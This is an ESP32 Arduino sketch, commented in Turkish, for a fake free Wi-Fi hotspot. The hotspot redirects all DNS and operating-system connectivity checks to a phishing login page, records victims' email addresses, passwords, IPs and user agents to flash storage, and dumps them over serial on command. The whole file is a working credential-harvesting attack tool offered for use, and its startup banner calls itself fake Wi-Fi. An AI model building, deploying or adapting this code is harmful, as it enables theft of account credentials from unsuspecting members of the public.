#include <WiFi.h>
#include <DNSServer.h>
#include <WebServer.h>

const char* AP_SSID = "Ucretsiz_WiFi";
const char* AP_PASS = "";
const char* CRED_FILE = "/creds.txt";
const uint16_t DNS_PORT = 53;

// ------------------------- GIRIS SAYFASI -------------------------
const char PORTAL_HTML[] PROGMEM = R"rawliteral(
<!DOCTYPE html>
<html lang="tr">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Wi-Fi Girisi</title>
<style>
  *{box-sizing:border-box;margin:0;padding:0}
  body{font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,Arial,sans-serif;
       background:linear-gradient(160deg,#0d3b8f 0%,#1767c6 55%,#3aa0e8 100%);
       min-height:100vh;display:flex;align-items:center;justify-content:center;padding:18px}
  .card{background:#fff;border-radius:18px;box-shadow:0 22px 60px rgba(0,20,60,.35);
        max-width:400px;width:100%;padding:30px 28px 24px}
  .logo{width:62px;height:62px;border-radius:50%;background:#e8f2ff;display:flex;
        align-items:center;justify-content:center;margin:0 auto 14px}
  h1{font-size:21px;color:#12233f;text-align:center;margin-bottom:6px}
  .sub{font-size:13.5px;color:#61708a;text-align:center;line-height:1.45;margin-bottom:20px}
  label{display:block;font-size:12.5px;font-weight:600;color:#33445f;margin:14px 0 6px}
  input{width:100%;padding:13px 14px;border:1.5px solid #d8e1ee;border-radius:10px;
        font-size:15px;outline:none;background:#fbfdff}
  input:focus{border-color:#1767c6;box-shadow:0 0 0 3px rgba(23,103,198,.15)}
  button{width:100%;margin-top:22px;padding:14px;border:0;border-radiimaus:10px;
         background:#1767c6;color:#fff;font-size:15.5px;font-weight:700;cursor:pointer}
  button:active{background:#0f4e9b}
  .foot{margin-top:18px;font-size:11.5px;color:#8a97ac;text-align:center;line-height:1.5}
</style>
</head>
<body>
  <div class="card">
    <div class="logo">
      <svg width="34" height="34" viewBox="0 0 24 24" fill="none" stroke="#1767c6" stroke-width="2" stroke-linecap="round">
        <path d="M2.5 8.5a15 15 0 0 1 19 0"/>
        <path d="M5.5 12a10.5 10.5 0 0 1 13 0"/>
        <path d="M8.7 15.4a6 6 0 0 1 6.6 0"/>
        <circle cx="12" cy="19" r="1.2" fill="#1767c6" stroke="none"/>
      </svg>
    </div>
    <h1>Ücretsiz Wi-Fi'ye Hoş Geldiniz</h1>
    <p class="sub">İnternete bağlanmak için hesabınızla giriş yapın.</p>
    <form method="POST" action="/login" autocomplete="off">
      <label for="email">E-posta adresi</label>
      <input id="email" name="email" type="email" placeholder="ornek@mail.com" required>
      <label for="password">Şifre</label>
      <input id="password" name="password" type="password" placeholder="••••••••" required>
      <button type="submit">Bağlan</button>
    </form>
    <div class="foot">Bağlan'a basarak kullanım koşullarını kabul etmiş olursunuz.</div>
  </div>
</body>
</html>
)rawliteral";

// ------------------------- BASARI SAYFASI ------------------------
const char DONE_HTML[] PROGMEM = R"rawliteral(
<!DOCTYPE html>
<html lang="tr">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Bağlantı Başarılı</title>
<style>
  *{box-sizing:border-box;margin:0;padding:0}
  body{font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,Arial,sans-serif;
       background:linear-gradient(160deg,#0d3b8f 0%,#1767c6 55%,#3aa0e8 100%);
       min-height:100vh;display:flex;align-items:center;justify-content:center;padding:18px}
  .card{background:#fff;border-radius:18px;box-shadow:0 22px 60px rgba(0,20,60,.35);
        max-width:400px;width:100%;padding:38px 28px 32px;text-align:center}
  .ok{width:74px;height:74px;border-radius:50%;background:#e7f8ee;margin:0 auto 18px;
      display:flex;align-items:center;justify-content:center}
  .ok svg{width:38px;height:38px}
  h1{font-size:21px;color:#12233f;margin-bottom:8px}
  p{font-size:14px;color:#61708a;line-height:1.5}
</style>
</head>
<body>
  <div class="card">
    <div class="ok">
      <svg viewBox="0 0 24 24" fill="none" stroke="#16a34a" stroke-width="2.6"
           stroke-linecap="round" stroke-linejoin="round">
        <path d="M4 12.5l5.2 5.2L20 6.8"/>
      </svg>
    </div>
    <h1>Giriş başarılı</h1>
    <p>Wi-Fi erişiminiz etkinleştirildi. İyi kullanımlar.</p>
  </div>
</body>
</html>
)rawliteral";

DNSServer dnsServer;
WebServer server(80);
String serialCmd;

String clean(String s) {
  s.replace("\r", " ");
  s.replace("\n", " ");
  s.replace("\t", " ");
  if (s.length() > 200) s = s.substring(0, 200);
  return s;
}

void saveLine(const String& line) {
  Serial.println("[CRED] " + line);

  if (!LittleFS.exists(CRED_FILE)) {
    File tmp = LittleFS.open(CRED_FILE, FILE_WRITE);
    if (tmp) tmp.close();
  }

  File f = LittleFS.open(CRED_FILE, FILE_APPEND);
  if (!f) {
    Serial.println("[!] Kayit dosyasi acilamadi");
    return;
  }
  f.println(line);
  f.close();
}

void dumpCreds() {
  Serial.println("---- KAYITLI VERILER ----");
  File f = LittleFS.open(CRED_FILE, FILE_READ);
  if (!f) {
    Serial.println("(kayit yok)");
    return;
  }
  while (f.available()) Serial.write(f.read());
  f.close();
  Serial.println("--------------------------");
}

void clearCreds() {
  if (LittleFS.exists(CRED_FILE)) LittleFS.remove(CRED_FILE);
  Serial.println("[+] Kayitlar silindi");
}

void printHelp() {
  Serial.println("[i] Komutlar: d = kayitlari dok | c = kayitlari sil | h = yardim");
}

void handleSerial() {
  while (Serial.available()) {
    char c = (char)Serial.read();
    if (c == '\n' || c == '\r') {
      serialCmd.trim();
      serialCmd.toLowerCase();
      if (serialCmd == "d") dumpCreds();
      else if (serialCmd == "c") clearCreds();
      else if (serialCmd == "h") printHelp();
      else if (serialCmd.length() > 0) Serial.println("? Bilinmeyen komut. 'h' yaz.");
      serialCmd = "";
    } else if (isPrintable(c)) {
      serialCmd += c;
    }
  }
}

void handlePortalPage() {
  server.sendHeader("Cache-Control", "no-store, no-cache, must-revalidate, max-age=0");
  server.sendHeader("Pragma", "no-cache");
  server.sendHeader("Expires", "-1");
  server.send_P(200, "text/html", PORTAL_HTML);
}

void handleAppleCaptive() {
  server.sendHeader("Location", "http://" + WiFi.softAPIP().toString() + "/portal", true);
  server.sendHeader("Cache-Control", "no-store, no-cache, must-revalidate, max-age=0");
  server.send(302, "text/html", "<HTML><HEAD><TITLE>Redirect</TITLE></HEAD><BODY><A HREF=\"/portal\">Continue</A></BODY></HTML>");
}

void handleLogin() {
  String email = clean(server.arg("email"));
  String pass  = clean(server.arg("password"));
  String ua    = clean(server.header("User-Agent"));
  String ip    = server.client().remoteIP().toString();
  unsigned long up = millis() / 1000UL;

  String extra;
  for (int i = 0; i < server.args(); i++) {
    String n = server.argName(i);
    if (n != "email" && n != "password") {
      extra += " " + clean(n) + "=" + clean(server.arg(i));
    }
  }

  String line = "[+" + String(up) + "s] ip=" + ip +
                " | email=" + email +
                " | pass=" + pass + extra +
                " | ua=" + ua;

  saveLine(line);

  server.sendHeader("Cache-Control", "no-store, no-cache, must-revalidate");
  server.send_P(200, "text/html", DONE_HTML);
}

void handleCatchAll() {
  if (server.method() == HTTP_POST) {
    handleLogin();
    return;
  }
  String url = "http://" + WiFi.softAPIP().toString() + "/portal";
  server.sendHeader("Location", url, true);
  server.sendHeader("Cache-Control", "no-store, no-cache, must-revalidate");
  server.send(302, "text/plain", "");
}

void registerCaptiveEndpoints() {
  server.on("/", HTTP_GET, handlePortalPage);
  server.on("/portal", HTTP_GET, handlePortalPage);

  server.on("/hotspot-detect.html", HTTP_GET, handleAppleCaptive);
  server.on("/library/test/success.html", HTTP_GET, handleAppleCaptive);

  server.on("/generate_204", HTTP_GET, handlePortalPage);
  server.on("/gen_204", HTTP_GET, handlePortalPage);
  server.on("/ncsi.txt", HTTP_GET, handlePortalPage);

  server.on("/connecttest.txt", HTTP_GET, handlePortalPage);
  server.on("/redirect", HTTP_GET, handlePortalPage);
  server.on("/fwlink", HTTP_GET, handlePortalPage);

  server.on("/success.txt", HTTP_GET, handlePortalPage);
  server.on("/canonical.html", HTTP_GET, handlePortalPage);

  server.on("/login", HTTP_POST, handleLogin);

  server.onNotFound(handleCatchAll);
}

void setup() {
  Serial.begin(115200);
  delay(300);

  if (!LittleFS.begin(true)) {
    Serial.println("[!] LittleFS baslatilamadi");
  }

  IPAddress local_IP(192, 168, 4, 1);
  IPAddress gateway(192, 168, 4, 1);
  IPAddress subnet(255, 255, 255, 0);

  WiFi.mode(WIFI_AP);
  WiFi.softAPConfig(local_IP, gateway, subnet);

  if (strlen(AP_PASS) >= 8) {
    WiFi.softAP(AP_SSID, AP_PASS);
  } else {
    WiFi.softAP(AP_SSID);
  }

  IPAddress ip = WiFi.softAPIP();

  Serial.println();
  Serial.println("==============================================");
  Serial.println(" Sahte Wi-Fi + Captive Portal hazir");
  Serial.print(" SSID   : "); Serial.println(AP_SSID);
  Serial.print(" Mod    : ");
  Serial.println(strlen(AP_PASS) >= 8 ? "WPA2 sifreli" : "Acik (sifresiz)");
  Serial.print(" Portal : http://"); Serial.println(ip);
  Serial.println("==============================================");

  dnsServer.setTTL(1);
  dnsServer.setErrorReplyCode(DNSReplyCode::NoError);
  dnsServer.start(DNS_PORT, "*", ip);

  registerCaptiveEndpoints();
  server.begin();

  printHelp();
}

void loop() {
  dnsServer.processNextRequest();
  server.handleClient();
  handleSerial();
}